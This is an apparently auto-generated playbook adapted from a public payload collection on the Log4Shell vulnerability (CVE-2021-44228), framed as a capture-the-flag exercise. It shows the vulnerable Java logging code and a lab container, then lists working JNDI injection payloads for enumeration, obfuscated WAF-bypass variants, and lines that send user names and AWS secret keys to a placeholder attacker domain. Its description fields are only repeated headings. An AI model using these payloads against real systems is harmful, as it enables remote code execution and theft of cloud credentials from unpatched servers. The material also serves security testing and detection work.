# CVE-2021-44228 Log4Shell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDA68E3AADB83F01`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CVE Exploits/Log4Shell.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CVE%20Exploits/Log4Shell.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Vulnerable code Payloads Scanning WAF Bypass Exploitation Environment variables exfiltration Remote Command Execution References

## Concept

Vulnerable code Payloads Scanning WAF Bypass Exploitation Environment variables exfiltration Remote Command Execution References

## Objective

Reproduce the documented solution for CVE-2021-44228 Log4Shell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerable code
- Payloads
- WAF Bypass
- Environment variables exfiltration

## Tools

python, file, docker

## Phases

### analysis: Vulnerable code

You can reproduce locally with: docker run --name vulnerable-app -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app using christophetd/log4shell-vulnerable-app or leonjza/log4jpwn

```java
public String index(@RequestHeader("X-Api-Version") String apiVersion) {
    logger.info("Received a request for API version " + apiVersion);
    return "Hello, world!";
}
```

### analysis: Payloads

Perform the documented Payloads step.

```bash
# Identify Java version and hostname
${jndi:ldap://${java:version}.domain/a}
${jndi:ldap://${env:JAVA_VERSION}.domain/a}
${jndi:ldap://${sys:java.version}.domain/a}
${jndi:ldap://${sys:java.vendor}.domain/a}
${jndi:ldap://${hostName}.domain/a}
${jndi:dns://${hostName}.domain}

# More enumerations keywords and variables
java:os
docker:containerId
web:rootDir
bundle:config:db.password
```

### exploitation: WAF Bypass

Perform the documented WAF Bypass step.

```bash
${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://{target_ip}:1389/a}

# using lower and upper
${${lower:jndi}:${lower:rmi}://{target_ip}:1389/poc}
${j${loWer:Nd}i${uPper::}://{target_ip}:1389/poc}
${jndi:${lower:l}${lower:d}a${lower:p}://loc${upper:a}lhost:1389/rce}

# using env to create the letter
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//[ATTACKER.DOMAIN.TLD]/a}
${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//[ATTACKER.DOMAIN.TLD]/a}
```

### exfiltration: Environment variables exfiltration

Perform the documented Environment variables exfiltration step.

```bash
${jndi:ldap://${env:USER}.${env:USERNAME}.[ATTACKER.DOMAIN.TLD]:1389/

# AWS Access Key
${jndi:ldap://${env:USER}.${env:USERNAME}.[ATTACKER.DOMAIN.TLD]:1389/${env:AWS_ACCESS_KEY_ID}/${env:AWS_SECRET_ACCESS_KEY}
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CVE Exploits/Log4Shell.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CVE%20Exploits/Log4Shell.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
